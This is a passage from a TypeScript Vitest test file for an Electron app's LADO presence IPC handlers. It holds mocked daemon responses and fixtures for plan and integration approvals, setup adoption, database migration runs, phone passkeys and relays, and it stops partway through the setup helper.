// @vitest-environment node
import { createHash } from "node:crypto";
import type { BaseWindow, MessageBoxOptions, WebContents } from "electron";
import { describe, expect, it, vi } from "vitest";
import type { components } from "../api/schema";
import {
	LADO_PRESENCE_ADOPT_SETUP_CHANNEL,
	LADO_PRESENCE_APPLY_DB_CHANGES_CHANNEL,
	LADO_PRESENCE_APPROVE_INTEGRATION_CHANNEL,
	LADO_PRESENCE_APPROVE_PLAN_CHANNEL,
	LADO_PRESENCE_CHANGE_CLAUDE_CHROME_CHANNEL,
	LADO_PRESENCE_CHANGE_DB_CHANGES_CHANNEL,
	LADO_PRESENCE_CHANGE_PROJECT_CHECKS_CHANNEL,
	LADO_PRESENCE_CHANGE_RULE_CHANNEL,
	LADO_PRESENCE_CHANGE_SETUP_CHANNEL,
	LADO_PRESENCE_CHANGE_WORKER_TOOLS_CHANNEL,
	LADO_PRESENCE_CONFIRM_RELAY_CHANNEL,
	LADO_PRESENCE_ENABLE_PHONE_APPROVAL_CHANNEL,
	LADO_PRESENCE_ENROLL_PHONE_PASSKEY_CHANNEL,
	LADO_PRESENCE_MERGE_INTEGRATION_CHANNEL,
	LADO_PRESENCE_RESTORE_SETUP_CHANNEL,
	LADO_PRESENCE_SET_LADO_MODE_CHANNEL,
	type LadoPresenceAdoptSetupResult,
	type LadoPresenceApplyDbChangesResult,
	type LadoPresenceApproval,
	type LadoPresenceApproveResult,
	type LadoPresenceChecksResult,
	type LadoPresenceClaudeChromeResult,
	type LadoPresenceDbChangeRun,
	type LadoPresenceDbChangeSettings,
	type LadoPresenceDbChangesResult,
	type LadoPresenceIntegration,
	type LadoPresenceIntegrationResult,
	type LadoPresenceMerge,
	type LadoPresenceMergeResult,
	type LadoPresenceModeResult,
	type LadoPresencePhoneApprovalResult,
	type LadoPresencePhonePasskeyResult,
	type LadoPresencePhoneStatus,
	type LadoPresenceProjectSettings,
	type LadoPresenceRelay,
	type LadoPresenceRelayResult,
	type LadoPresenceRestoreSetupResult,
	type LadoPresenceRule,
	type LadoPresenceRuleChangeResult,
	type LadoPresenceSetupChangeResult,
	type LadoPresenceSetupEntry,
	type LadoPresenceWorkerToolsResult,
} from "../shared/lado-presence";
import type { AppLocale } from "../shared/ui-locale";
import {
	LADO_PRESENCE_HEADER,
	ladoPresenceKey,
	registerLadoPresenceIpc,
	signLadoPresence,
	type LadoPresenceDeps,
} from "./lado-presence";
import { trayCatalogs } from "./tray-catalog.generated";

const SHA = "a".repeat(64);
const POLICY_SHA = "c".repeat(64);
const BASE = "http://127.0.0.1:3001";
const CEILING = "agent.permission.ceiling";
// What setup's clock and random bytes give every proof.
const NONCE = "AAAAAAAAAAAAAAAAAAAAAA";
const EXPIRES = 1792400000;
// backend/internal/service/ladopresence TestSignMatchesTheDesktopApp pins the
// same vector, so the two signers cannot drift apart.
const VECTOR = "v1.AAAAAAAAAAAAAAAAAAAAAA.1792400000.eh5sJcCnuuZHmMIBJ7sPF9UVbNtH_31e7ODo_8twalk";
const VECTOR_BODY = `{"sha256":"${SHA}"}`;

type PlanOverrides = { valid?: boolean; latest?: boolean; title?: string };

function planResponse(overrides: PlanOverrides = {}): components["schemas"]["LadoPlanResponse"] {
	return {
		approved: false,
		content: "---\ntask: lado-task-1\n---\n",
		latest: overrides.latest ?? true,
		plan: { acceptanceCriteria: [], affectedPaths: [], body: "", changeKinds: [], reviewRequired: false, steps: [], testCommands: [], parts: [], integrationSteps: [], warnings: [] },
		revision: {
			createdAt: "2026-10-20T00:00:00Z",
			id: "lado-plan-1",
			issueSnapshotSha256: "b".repeat(64),
			number: 3,
			problems: [],
			requestId: "lado-request-1",
			sha256: SHA,
			source: "agent",
			taskId: "lado-task-1",
			valid: overrides.valid ?? true,
		},
		task: {
			createdAt: "2026-10-20T00:00:00Z",
			id: "lado-task-1",
			issue: {
				number: 12,
				observedAt: "2026-10-20T00:00:00Z",
				ref: "github:acme/demo#12",
				state: "open",
				title: overrides.title ?? "Fix the flaky login test",
				url: "https://github.com/acme/demo/issues/12",
			},
			plan: { requestPending: false },
			projectId: "demo",
			repository: "github:acme/demo",
			state: "planned",
		},
	};
}

type EffectiveOverrides = Partial<components["schemas"]["LadoEffectiveResponse"]>;

function effectiveRule(ruleId: string, on: boolean, isProtected = false): components["schemas"]["LadoEffectiveRuleResponse"] {
	return {
		builtin: true,
		category: "workflow",
		enforcement: ["workflow_gate"],
		global: on ? "on" : "off",
		name: ruleId,
		on,
		project: "inherit",
		protected: isProtected,
		ruleId,
		source: { scope: "global", scopeId: "", state: on ? "on" : "off" },
		strength: "prevents",
		task: "inherit",
		version: 1,
	};
}

function effectiveResponse(overrides: EffectiveOverrides = {}): components["schemas"]["LadoEffectiveResponse"] {
	return {
		agent: { harness: "claude-code", model: "", source: "project" },
		aoRules: [],
		blocking: false,
		capabilities: [],
		permissionCeiling: "auto",
		permissionMode: "auto",
		problems: [],
		projectId: "demo",
		prompt: "",
		rules: [
			effectiveRule("plan.approval.required", true, true),
			effectiveRule(CEILING, true, true),
			effectiveRule("git.commit.message.korean", false),
		],
		snapshotSha256: POLICY_SHA,
		taskId: "lado-task-1",
		setup: { items: [], aoSystemSha256: "", conflicts: [], accepted: [] },
		compactApplies: true,
		compactWindow: 200_000,
		orchestratorCompactWindow: 200_000,
		compactWarnings: [],
		...overrides,
	};
}

function ceilingRule(overrides: Partial<LadoPresenceRule> = {}): LadoPresenceRule {
	return {
		archived: false,
		builtin: true,
		category: "tools",
		ceiling: { mode: "auto" },
		conflictsWith: [],
		createdAt: "2026-10-20T00:00:00Z",
		enforcement: ["tool_policy"],
		global: "on",
		id: CEILING,
		instruction: "",
		name: "Permission ceiling",
		overrides: [],
		protected: true,
		sha256: "d".repeat(64),
		strength: "prevents",
		updatedAt: "2026-10-21T00:00:00Z",
		version: 2,
		versionId: "lado-rule-version-2",
		...overrides,
	};
}

const changedCeiling = ceilingRule({ ceiling: { mode: "bypass-permissions" }, version: 3, versionId: "lado-rule-version-3" });

// The hash the daemon gives a project without check commands.
const NO_COMMANDS_SHA = "4f53cda18c2baa0c0354bb5f9a3ecbe5ed12ab4d8e11ba873c2f11161202b945";

function settingsResponse(ladoMode = true): LadoPresenceProjectSettings {
	return { projectId: "demo", ladoMode, maxConcurrent: 1, checkCommands: [], checkCommandsSha256: NO_COMMANDS_SHA, checkTimeoutMinutes: 30, overlapWait: true, overlapIgnore: [], overlapIgnoreIsDefault: true, runDirectly: true, mergeDeploys: false };
}

function projectResponse(name = "Demo app"): components["schemas"]["ProjectGetResponse"] {
	return {
		status: "ok",
		project: {
			defaultBranch: "main",
			folderMissing: false,
			id: "demo",
			kind: "single_repo",
			name,
			path: "/home/dev/demo",
			repo: "acme/demo",
		},
	};
}

const approval: LadoPresenceApproval = {
	approvedAt: "2026-10-20T00:01:00Z",
	id: "lado-approval-1",
	revisionId: "lado-plan-1",
	sha256: SHA,
	taskId: "lado-task-1",
};

function json(status: number, body: unknown): Response {
	return new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json" } });
}

// LADO fork: local setup's adoption, restore and changes (step 7).
const PLAN_SHA = "e".repeat(64);
const CHANGE_SHA = "7".repeat(64);
const DRIFT_SHA = "d".repeat(64);
const UNREADABLE = "LADO_PRESENCE_ANSWER_UNREADABLE";
const setupEntries: LadoPresenceSetupEntry[] = [
	{ tool: "claude-code", kind: "skill", name: "review", action: "move" },
	{ tool: "claude-code", kind: "setting", name: "hooks", action: "move" },
	{ tool: "codex", kind: "mcp_server", name: "search", action: "move" },
	{ tool: "claude-code", kind: "setting", name: "theme", action: "keep" },
];

type AdoptResponse = components["schemas"]["LadoSetupAdoptResponse"];
type PreviewOverrides = Partial<AdoptResponse["preview"]>;

function adoptionPreview(overrides: PreviewOverrides = {}, entries = setupEntries): AdoptResponse {
	return {
		adoptionId: "",
		applied: false,
		items: [],
		state: "",
		verification: [],
		warnings: [],
		preview: {
			conflicts: [],
			// The daemon sorts the entries by tool, kind and name.
			entries: [...entries]
				.sort((a, b) => `${a.tool}/${a.kind}/${a.name}`.localeCompare(`${b.tool}/${b.kind}/${b.name}`))
				.map((entry) => ({
					...entry,
					delivery: entry.action === "move" ? (entry.tool === "codex" ? "overlay" : "home") : "",
					keptInPlace: [],
					managedPath: entry.action === "move" ? `/state/lado/harness/${entry.tool}/${entry.name}` : "",
					originPath: `/home/dev/.claude/${entry.name}`,
					sha256: "f".repeat(64),
					size: 12,
				})),
			os: "linux",
			planSha256: PLAN_SHA,
			preconditions: { ok: true, os: "linux", processes: [], processesIgnored: false, sessions: [], unverified: [] },
			rewrites: [],
			warnings: ["LADO_SETUP_DIRECT_USE_STOPS"],
			...overrides,
		},
	};
}

const adopted: AdoptResponse = { ...adoptionPreview(), adoptionId: "adoption-1", applied: true, state: "completed" };

function setupItem(overrides: Partial<components["schemas"]["LadoSetupItemResponse"]> = {}): components["schemas"]["LadoSetupItemResponse"] {
	return {
		adoptionId: "adoption-1",
		createdAt: "2026-10-26T00:00:00Z",
		id: "item-1",
		kind: "mcp_server",
		live: true,
		name: "search",
		originPath: "/home/dev/.claude.json#mcpServers.search",
		tool: "claude-code",
		...overrides,
	};
}

type Preconditions = components["schemas"]["LadoSetupPreconditionsResponse"];
const nothingRunning: Preconditions = { ok: true, os: "linux", processes: [], processesIgnored: false, sessions: [], unverified: [] };

function adoptionDetail(
	overrides: Partial<components["schemas"]["LadoSetupAdoptionResponse"]> = {},
	backupReadable = true,
	preconditions: Preconditions | undefined = nothingRunning,
): components["schemas"]["LadoSetupAdoptionDetailResponse"] {
	return {
		adoption: {
			actor: "human",
			createdAt: "2026-10-26T00:00:00Z",
			errorMessage: "",
			id: "adoption-1",
			itemCount: 3,
			manifestSha256: "b".repeat(64),
			os: "linux",
			planSha256: PLAN_SHA,
			state: "completed",
			...overrides,
		},
		backup: [],
		backupReadable,
		items: [setupItem(), setupItem({ id: "item-2", kind: "skill", name: "review" }), setupItem({ id: "item-3", kind: "setting", name: "hooks" })],
		...(preconditions ? { preconditions } : {}),
	};
}

const restored: components["schemas"]["LadoSetupRestoreResponse"] = {
	adoptionId: "adoption-1",
	applied: true,
	report: { entries: [] },
	restoredAt: "2026-10-26T01:00:00Z",
	warnings: [],
};

type ChangeResponse = components["schemas"]["LadoSetupChangeResponse"];

function changePreview(overrides: Partial<ChangeResponse> = {}): ChangeResponse {
	return {
		actor: "",
		applied: false,
		changeSha256: CHANGE_SHA,
		conflictsAdded: [],
		conflictsRemoved: [],
		impact: { projects: [], tasks: [] },
		item: setupItem({ adoptionId: "", id: "", originPath: "" }),
		needsPresence: true,
		op: "create",
		pins: 0,
		warnings: [],
		...overrides,
	};
}

// The item as it resolves in a project or task, from LadoSetupItemListResponse.
function scopeItem(overrides: Partial<components["schemas"]["LadoSetupItemStateResponse"]> = {}): components["schemas"]["LadoSetupItemStateResponse"] {
	return {
		global: "on",
		installedSha256: "",
		itemId: "item-1",
		kind: "mcp_server",
		name: "search",
		on: true,
		project: "force_off",
		sha256: "f".repeat(64),
		source: { scope: "project", scopeId: "demo", state: "force_off" },
		task: "inherit",
		tool: "claude-code",
		version: 1,
		versionId: "version-1",
		...overrides,
	};
}

// LADO fork: verification and the integration approval (step 8).
const HEAD = "1234567890abcdef1234567890abcdef12345678";
const VERIFY_SHA = "9".repeat(64);
const PR_URL = "https://github.com/acme/demo/pull/7";
const PATHS_RULE = "paths.protected";
type ExecutionResponse = components["schemas"]["LadoExecutionResponse"];
type VerifyItem = components["schemas"]["LadoVerifyItemResponse"];

function executionResponse(overrides: Partial<ExecutionResponse> = {}): ExecutionResponse {
	return {
		attempt: 1,
		base: { dispatchSha: "f".repeat(40) },
		plan: { approvedAt: "2026-10-27T00:00:00Z", number: 3, revisionId: "lado-plan-1", sha256: SHA },
		pr: { closed: false, headSha: HEAD, merged: false, number: 7, targetBranch: "main", title: "fix: 로그인 테스트", url: PR_URL },
		sessionEnded: false,
		sessionId: "demo-7",
		state: "integration_pending",
		snapshot: {
			agent: "claude-code",
			permissionCeiling: "auto",
			permissionMode: "auto",
			prompt: "",
			rules: [],
			setup: [],
			sha256: POLICY_SHA,
		},
		startedAt: "2026-10-27T00:00:00Z",
		task: { id: "lado-task-1", issueRef: "github:acme/demo#12", issueUrl: "https://github.com/acme/demo/issues/12", title: "Fix the flaky login test" },
		...overrides,
	};
}

// What needs confirming: an unclear commit, paths outside the plan and an
// unprotected base branch; review and evidence only inform.
const confirmItems: VerifyItem[] = [
	{ kind: "required_checks", outcome: "pass", details: { required: ["ci"], rulesetRead: true, checks: [] } },
	{ kind: "commands", outcome: "pass", details: { runs: [] } },
	{
		kind: "commit_messages",
		outcome: "confirm",
		code: "commit_messages_unclear",
		details: {
			commits: [
				{ sha: "abcdef1234567890abcdef1234567890abcdef12", subject: "update", result: "unclear" },
				{ sha: "bcdef1234567890abcdef1234567890abcdef123", subject: "로그인 테스트 고침", result: "ok" },
			],
			prTitle: { text: "fix: 로그인 테스트", result: "ok" },
		},
	},
	{
		kind: "paths",
		outcome: "confirm",
		code: "outside_plan",
		details: { protected: [], outsidePlan: ["docs/a.md", "docs/b.md", "src/c.ts", "src/d.ts"], outsideCount: 4 },
	},
	{ kind: "base_branch", outcome: "pass", code: "no_local_branch", details: { branch: "main", remote: "origin", moved: [], alreadyOnBase: false } },
	{
		kind: "protection",
		outcome: "confirm",
		code: "unprotected",
		details: { provider: "github", repo: "acme/demo", branch: "main", missing: ["pull_request", "required_status_checks:lado/integration"] },
	},
	{ kind: "review", outcome: "info", code: "not_required", details: {} },
	{ kind: "evidence", outcome: "info", details: { criteria: [] } },
];
const confirmCodes = ["commit_messages_unclear", "outside_plan", "unprotected"];

type Recommendation = LadoPresenceIntegration["recommendation"];
type IntegrationOverrides = {
	outcome?: "pass" | "wait" | "fail" | "confirm";
	items?: VerifyItem[];
	confirm?: string[];
	headSha?: string;
	recommendation?: Recommendation;
};

// Nothing holds the merge back: LADO recommends merging now (#31).
const mergeNow: Recommendation = { mode: "merge_now", fixed: false, reasons: [] };
// A head with pre-merge SQL merges right after LADO applies it (ADR 0013).
const dbChangeOnly: Recommendation = { mode: "merge_now", fixed: true, reasons: [{ code: "db_change" }] };

function integrationPreview(overrides: IntegrationOverrides = {}): LadoPresenceIntegration {
	return {
		confirm: overrides.confirm ?? confirmCodes,
		recommendation: overrides.recommendation ?? mergeNow,
		verification: {
			computedAt: "2026-10-27T00:05:00Z",
			evidence: [],
			headSha: overrides.headSha ?? HEAD,
			items: overrides.items ?? confirmItems,
			outcome: overrides.outcome ?? "confirm",
			prUrl: PR_URL,
			sha256: VERIFY_SHA,
		},
		verificationSha256: VERIFY_SHA,
	};
}

const integrationApproved: LadoPresenceIntegration = {
	...integrationPreview(),
	approval: {
		acknowledged: confirmCodes,
		actor: "human",
		approvedAt: "2026-10-27T00:06:00Z",
		headSha: HEAD,
		id: "lado-integration-1",
		targetBranch: "main",
		statusAttempts: 1,
		statusPostedAt: "2026-10-27T00:06:01Z",
		statusState: "posted",
		verificationSha256: VERIFY_SHA,
	},
};

// Where LADO's merge of an approved head stands (#31).
function mergeAnswer(overrides: Partial<LadoPresenceMerge> = {}): LadoPresenceMerge {
	return {
		attempts: 0,
		headSha: HEAD,
		mode: "approve_only",
		prUrl: PR_URL,
		reasons: [],
		recommendedMode: "merge_now",
		state: "waiting",
		updatedAt: "2026-10-27T00:06:00Z",
		...overrides,
	};
}

function pathsRule(globs: string[], overrides: Partial<LadoPresenceRule> = {}): LadoPresenceRule {
	return ceilingRule({
		category: "git",
		ceiling: undefined,
		enforcement: ["validator", "prompt"],
		id: PATHS_RULE,
		name: "Protected paths",
		paths: { globs },
		version: 1,
		versionId: "lado-rule-version-paths-1",
		...overrides,
	});
}

// LADO fork: production database changes tied to the integration approval (#97).
type DbRepoSettings = components["schemas"]["LadoDBChangeRepoSettingsResponse"];
type DbPR = components["schemas"]["LadoDBChangePRResponse"];
type DbFile = components["schemas"]["LadoDBChangeFileResponse"];
const DB_SETTINGS_SHA = "d".repeat(64);
const BLOB_A = "a1".repeat(20);
const BLOB_B = "b2".repeat(20);
const BLOB_C = "c3".repeat(20);

function dbRepo(overrides: Partial<DbRepoSettings> = {}): DbRepoSettings {
	return {
		repo: "",
		name: "demo",
		enabled: true,
		paths: ["scripts/migrations/*.sql"],
		command: 'psql "$LADO_DB_DSN" -v ON_ERROR_STOP=1 -f {file}',
		timeoutMinutes: 0,
		secretNames: ["LADO_DB_DSN"],
		storedSecretNames: ["LADO_DB_DSN"],
		baselineCommit: "f".repeat(40),
		enabledAt: "2026-11-01T00:00:00Z",
		updatedAt: "2026-11-01T00:00:00Z",
		sha256: DB_SETTINGS_SHA,
		...overrides,
	};
}

function dbSettingsResponse(repositories: DbRepoSettings[] = [dbRepo()]): LadoPresenceDbChangeSettings {
	return { projectId: "demo", repositories, sha256: "e".repeat(64) };
}

function dbFile(path: string, blobSha: string, overrides: Partial<DbFile> = {}): DbFile {
	return { path, blobSha, phase: "pre_merge", status: "pending", attempts: 0, ...overrides };
}

function dbRun(overrides: Partial<LadoPresenceDbChangeRun> = {}): LadoPresenceDbChangeRun {
	return {
		id: "lado-db-run-1",
		repo: "",
		sessionId: "demo-7",
		taskId: "lado-task-1",
		prUrl: PR_URL,
		headSha: HEAD,
		kind: "pre_merge",
		trigger: "approval",
		state: "failed",
		attempts: 1,
		createdAt: "2026-11-02T00:00:00Z",
		updatedAt: "2026-11-02T00:00:00Z",
		...overrides,
	};
}

function dbPR(overrides: Partial<DbPR> = {}): DbPR {
	return {
		prUrl: PR_URL,
		headSha: HEAD,
		repo: "",
		files: [
			dbFile("scripts/migrations/001_users.sql", BLOB_A, { status: "applied", attempts: 1, appliedAt: "2026-11-02T00:00:00Z" }),
			dbFile("scripts/migrations/002_orders.sql", BLOB_B, { status: "failed", attempts: 1, lastMessage: "exit 3" }),
			dbFile("scripts/migrations/003_drop.sql", BLOB_C, { phase: "after_deploy" }),
		],
		modified: [],
		runs: [dbRun()],
		...overrides,
	};
}

function dbExecution(prs: DbPR[] = [dbPR()]): components["schemas"]["LadoDBChangeExecutionResponse"] {
	return { sessionId: "demo-7", taskId: "lado-task-1", prs };
}

// The LADO worker tools setting as the daemon starts with it (#67).
function workerToolsSettings(overrides: Partial<{ trim: boolean; mcpServers: string[] }> = {}) {
	return { trim: true, mcpServers: ["atuin", "claude-in-chrome", "cua-driver"], ...overrides };
}

const PHONE_ORIGIN = "https://desk.tail1234.ts.net:8444";
const CREDENTIAL_SHA = "5e".repeat(32);

function phoneStatus(overrides: Partial<LadoPresencePhoneStatus> = {}): LadoPresencePhoneStatus {
	return {
		supported: true,
		enabled: false,
		listening: false,
		origin: "",
		ownerLogin: "",
		rpId: "",
		// The daemon names the port it serves on, or would, even before it was ever on.
		servePort: 8444,
		pairingPending: false,
		...overrides,
	};
}

function phonePairing(overrides: Partial<components["schemas"]["LadoPhonePairingResponse"]> = {}): components["schemas"]["LadoPhonePairingResponse"] {
	return {
		deviceHint: "iPhone",
		login: "owner@example.com",
		createdAt: "2026-11-24T10:00:00Z",
		fingerprint: CREDENTIAL_SHA.slice(0, 8),
		credentialSha256: CREDENTIAL_SHA,
		...overrides,
	};
}

const phonePasskey: components["schemas"]["LadoPhonePasskeyResponse"] = {
	id: "lpk_1",
	fingerprint: CREDENTIAL_SHA.slice(0, 8),
	deviceHint: "iPhone",
	login: "owner@example.com",
	rpId: "desk.tail1234.ts.net",
	createdAt: "2026-11-24T10:01:00Z",
	revoked: false,
	cloneWarning: false,
};

// A terminal orchestrator's relay that waits for the developer, twenty
// minutes before its deadline on setup's clock.
const RELAY_ID = "lado-relay-0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0";
const RELAY_INSTRUCTION = "Run the migration tests again.\n  Then push.";
const RELAY_CONFIRM_BY = new Date(1_792_399_940_000 + 20 * 60_000).toISOString();

function relayRecord(overrides: Partial<LadoPresenceRelay> = {}): LadoPresenceRelay {
	return {
		id: RELAY_ID,
		projectId: "demo",
		taskId: "task-1",
		orchestratorSessionId: "demo-orchestrator-1",
		workerSessionId: "demo-7",
		workerRole: "part",
		partId: "api",
		instruction: RELAY_INSTRUCTION,
		evidence: "migration 테스트 다시 돌려",
		evidenceMessageId: "",
		beyondEvidence: false,
		outsidePlan: false,
		outsidePlanReasons: [],
		state: "awaiting_confirmation",
		confirmBy: RELAY_CONFIRM_BY,
		createdAt: "2026-10-18T09:50:00Z",
		...overrides,
	};
}

function relayDetail(overrides: Partial<LadoPresenceRelay> = {}) {
	return { relay: relayRecord(overrides), issueRef: "github:lloyd/demo#41", issueTitle: "Relay from a terminal" };
}

type Route = () => Response | Promise<Response>;
type Routes = {
	plan?: Route;
	effective?: Route;
	approve?: Route;
	rule?: Route;
	patch?: Route;
	settings?: Route;
	project?: Route;
	put?: Route;
	adoptPreview?: Route;
	adopt?: Route;
	adoption?: Route;
	restore?: Route;
	changePreview?: Route;
	change?: Route;
	scopeItems?: Route;
	execution?: Route;
	integrationPreview?: Route;
	integration?: Route;
	mergePreview?: Route;
	merge?: Route;
	chrome?: Route;
	chromePut?: Route;
	workerTools?: Route;
	workerToolsPut?: Route;
	dbSettings?: Route;
	dbSettingsPut?: Route;
	dbChanges?: Route;
	dbFile?: (url: URL) => Response | Promise<Response>;
	dbApply?: Route;
	phoneStatus?: Route;
	phoneEnable?: Route;
	phoneLookup?: Route;
	phoneEnroll?: Route;
	relay?: Route;
	relayConfirm?: Route;
};

function setup(overrides: Partial<LadoPresenceDeps> = {}, routes: Routes = {}) {
	type Handler = (event: unknown, input?: unknown) => Promise<unknown>;
	const handlers = new Map<string, Handler>();
	const shell = { id: 1 } as unknown as WebContents;
	const window = { id: 2, isDestroyed: () => false, setEnabled: vi.fn() } as unknown as BaseWindow;
	const calls: { url: string; init: RequestInit }[] = [];
	const fetch = vi.fn(async (url: string, init: RequestInit) => {
		calls.push({ url, init });
		const { pathname } = new URL(url);
		if (pathname.endsWith("/db-changes/settings")) {
			if (init.method === "GET") return routes.dbSettings ? routes.dbSettings() : json(200, dbSettingsResponse());
			return routes.dbSettingsPut ? routes.dbSettingsPut() : json(200, dbSettingsResponse([dbRepo({ sha256: "0".repeat(64) })]));
		}
		if (pathname.endsWith("/db-changes/file")) {
			if (routes.dbFile) return routes.dbFile(new URL(url));
			const blobSha = new URL(url).searchParams.get("blobSha") ?? "";
			return json(200, { path: "x.sql", blobSha, content: `-- ${blobSha.slice(0, 4)}\n\nALTER TABLE users\n  ADD COLUMN age int;\nSELECT 1;\n`, truncated: false });
		}
		if (pathname.startsWith("/api/v1/lado/relays/")) {
			if (pathname.endsWith("/confirm")) return routes.relayConfirm ? routes.relayConfirm() : json(200, relayRecord({ state: "delivered" }));
			return routes.relay ? routes.relay() : json(200, relayDetail());
		}
		if (pathname.startsWith("/api/v1/lado/phone/")) {
			if (pathname.endsWith("/status")) return routes.phoneStatus ? routes.phoneStatus() : json(200, phoneStatus());
			if (pathname.endsWith("/enable")) return routes.phoneEnable ? routes.phoneEnable() : json(200, phoneStatus({ enabled: true, listening: true }));
			if (pathname.endsWith("/pairings/lookup")) return routes.phoneLookup ? routes.phoneLookup() : json(200, phonePairing());
			if (pathname.endsWith("/passkeys")) return routes.phoneEnroll ? routes.phoneEnroll() : json(200, phonePasskey);
		}
		if (pathname.endsWith("/db-changes/apply")) return routes.dbApply ? routes.dbApply() : json(200, dbRun({ state: "queued" }));
		if (pathname.endsWith("/db-changes")) return routes.dbChanges ? routes.dbChanges() : json(200, dbExecution());
		if (pathname === "/api/v1/lado/claude-chrome") {
			if (init.method === "GET") return routes.chrome ? routes.chrome() : json(200, { chatSessions: true, ladoWorkers: false });
			return routes.chromePut ? routes.chromePut() : json(200, JSON.parse(String(init.body)));
		}
		if (pathname === "/api/v1/lado/worker-tools") {
			if (init.method === "GET") return routes.workerTools ? routes.workerTools() : json(200, workerToolsSettings());
			return routes.workerToolsPut ? routes.workerToolsPut() : json(200, JSON.parse(String(init.body)));
		}
		if (pathname.startsWith("/api/v1/lado/setup/")) {
			// A delete asks for its dry run in the query.
			const dryRun =
				new URL(url).searchParams.get("dryRun") === "true" ||
				(typeof init.body === "string" && init.body !== "" && JSON.parse(init.body).dryRun === true);
			if (init.method === "GET" && pathname === "/api/v1/lado/setup/items") {
				return routes.scopeItems ? routes.scopeItems() : json(200, { items: [scopeItem()] });
			}
			if (pathname === "/api/v1/lado/setup/adoptions") {
				if (dryRun) return routes.adoptPreview ? routes.adoptPreview() : json(200, adoptionPreview());
				return routes.adopt ? routes.adopt() : json(200, adopted);
			}
			if (pathname.endsWith("/restore")) return routes.restore ? routes.restore() : json(200, restored);
			if (pathname.startsWith("/api/v1/lado/setup/adoptions/")) return routes.adoption ? routes.adoption() : json(200, adoptionDetail());
			if (dryRun) return routes.changePreview ? routes.changePreview() : json(200, changePreview());
			return routes.change ? routes.change() : json(200, changePreview({ applied: true, actor: "human" }));
		}
		if (pathname.endsWith("/integration-merge")) {
			if (typeof init.body === "string" && JSON.parse(init.body).dryRun === true) {
				return routes.mergePreview ? routes.mergePreview() : json(200, mergeAnswer({ state: "waiting" }));
			}
			return routes.merge ? routes.merge() : json(200, mergeAnswer({ state: "queued", requestedBy: "human:dev-presence" }));
		}
		if (pathname.startsWith("/api/v1/lado/executions/")) {
			if (init.method === "GET") return routes.execution ? routes.execution() : json(200, executionResponse());
			if (typeof init.body === "string" && JSON.parse(init.body).dryRun === true) {
				return routes.integrationPreview ? routes.integrationPreview() : json(200, integrationPreview());
			}
			return routes.integration ? routes.integration() : json(200, integrationApproved);
		}
		if (init.method === "GET" && pathname.startsWith("/api/v1/lado/plans/")) {
			return routes.plan ? routes.plan() : json(200, planResponse());
		}
		if (init.method === "GET" && pathname === "/api/v1/lado/effective") {
			return routes.effective ? routes.effective() : json(200, effectiveResponse());
		}
		if (init.method === "GET" && pathname.startsWith("/api/v1/lado/projects/")) {
			return routes.settings ? routes.settings() : json(200, settingsResponse());
		}
		if (init.method === "GET" && pathname.startsWith("/api/v1/projects/")) {
			return routes.project ? routes.project() : json(200, projectResponse());
		}
		if (init.method === "PUT") return routes.put ? routes.put() : json(200, settingsResponse(false));
		if (init.method === "GET") return routes.rule ? routes.rule() : json(200, { rule: ceilingRule(), versions: [] });
		if (init.method === "PATCH") {
			return routes.patch ? routes.patch() : json(200, { applied: true, impact: { projects: [], tasks: [] }, rule: changedCeiling });
		}
		return routes.approve ? routes.approve() : json(200, approval);
	});
	const dialog = { showMessageBox: vi.fn(async (..._args: unknown[]) => ({ response: 1, checkboxChecked: false })) };
	registerLadoPresenceIpc({
		ipcMain: { handle: (channel: string, handler: Handler) => handlers.set(channel, handler) } as unknown as LadoPresenceDeps["ipcMain"],
		dialog: dialog as unknown as LadoPresenceDeps["dialog"],
		fetch,
		token: () => "desktop-token",
		daemonBaseUrl: () => BASE,
		parentWindow: () => window,
		locale: () => "en",
		isTrustedSender: (sender) => sender === shell,
		// With these, every proof has NONCE and EXPIRES, the pinned vector's.
		now: () => 1_792_399_940_000,
		randomBytes: (size) => new Uint8Array(size),
		...overrides,
	});
	const approveHandler = handlers.get(LADO_PRESENCE_APPROVE_PLAN_CHANNEL);
	const changeRuleHandler = handlers.get(LADO_PRESENCE_CHANGE_RULE_CHANNEL);
	const setModeHandler = handlers.get(LADO_PRESENCE_SET_LADO_MODE_CHANNEL);
	const adoptSetupHandler = handlers.get(LADO_PRESENCE_ADOPT_SETUP_CHANNEL);
	const restoreSetupHandler = handlers.get(LADO_PRESENCE_RESTORE_SETUP_CHANNEL);
	const changeSetupHandler = handlers.get(LADO_PRESENCE_CHANGE_SETUP_CHANNEL);
	const integrationHandler = handlers.get(LADO_PRESENCE_APPROVE_INTEGRATION_CHANNEL);
	const checksHandler = handlers.get(LADO_PRESENCE_CHANGE_PROJECT_CHECKS_CHANNEL);
	const chromeHandler = handlers.get(LADO_PRESENCE_CHANGE_CLAUDE_CHROME_CHANNEL);
	const workerToolsHandler = handlers.get(LADO_PRESENCE_CHANGE_WORKER_TOOLS_CHANNEL);
	const dbChangesHandler = handlers.get(LADO_PRESENCE_CHANGE_DB_CHANGES_CHANNEL);
	const dbApplyHandler = handlers.get(LADO_PRESENCE_APPLY_DB_CHANGES_CHANNEL);
	const enablePhoneHandler = handlers.get(LADO_PRESENCE_ENABLE_PHONE_APPROVAL_CHANNEL);
	const enrollPhoneHandler = handlers.get(LADO_PRESENCE_ENROLL_PHONE_PASSKEY_CHANNEL);
	const mergeHandler = handlers.get(LADO_PRESENCE_MERGE_INTEGRATION_CHANNEL);
	const relayHandler = handlers.get(LADO_PRESENCE_CONFIRM_RELAY_CHANNEL);
	if (
		!approveHandler ||
		!changeRuleHandler ||
		!setModeHandler ||
		!adoptSetupHandler ||
		!restoreSetupHandler ||
		!changeSetupHandler ||
		!integrationHandler ||
		!checksHandler ||
		!chromeHandler ||
		!workerToolsHandler ||
		!dbChangesHandler ||
		!dbApplyHandler ||
		!enablePhoneHandler ||
		!enrollPhoneHandler ||
		!mergeHandler ||
		!relayHandler
	) {
		throw new Error("a presence channel is not registered");
	}
	return {
		approve: (input: unknown, sender: unknown = shell) =>
			approveHandler({ sender }, input) as Promise<LadoPresenceApproveResult>,
		changeRule: (input: unknown, sender: unknown = shell) =>
			changeRuleHandler({ sender }, input) as Promise<LadoPresenceRuleChangeResult>,
		setMode: (input: unknown, sender: unknown = shell) =>
			setModeHandler({ sender }, input) as Promise<LadoPresenceModeResult>,
		adoptSetup: (input: unknown, sender: unknown = shell) =>
			adoptSetupHandler({ sender }, input) as Promise<LadoPresenceAdoptSetupResult>,
		restoreSetup: (input: unknown, sender: unknown = shell) =>
			restoreSetupHandler({ sender }, input) as Promise<LadoPresenceRestoreSetupResult>,
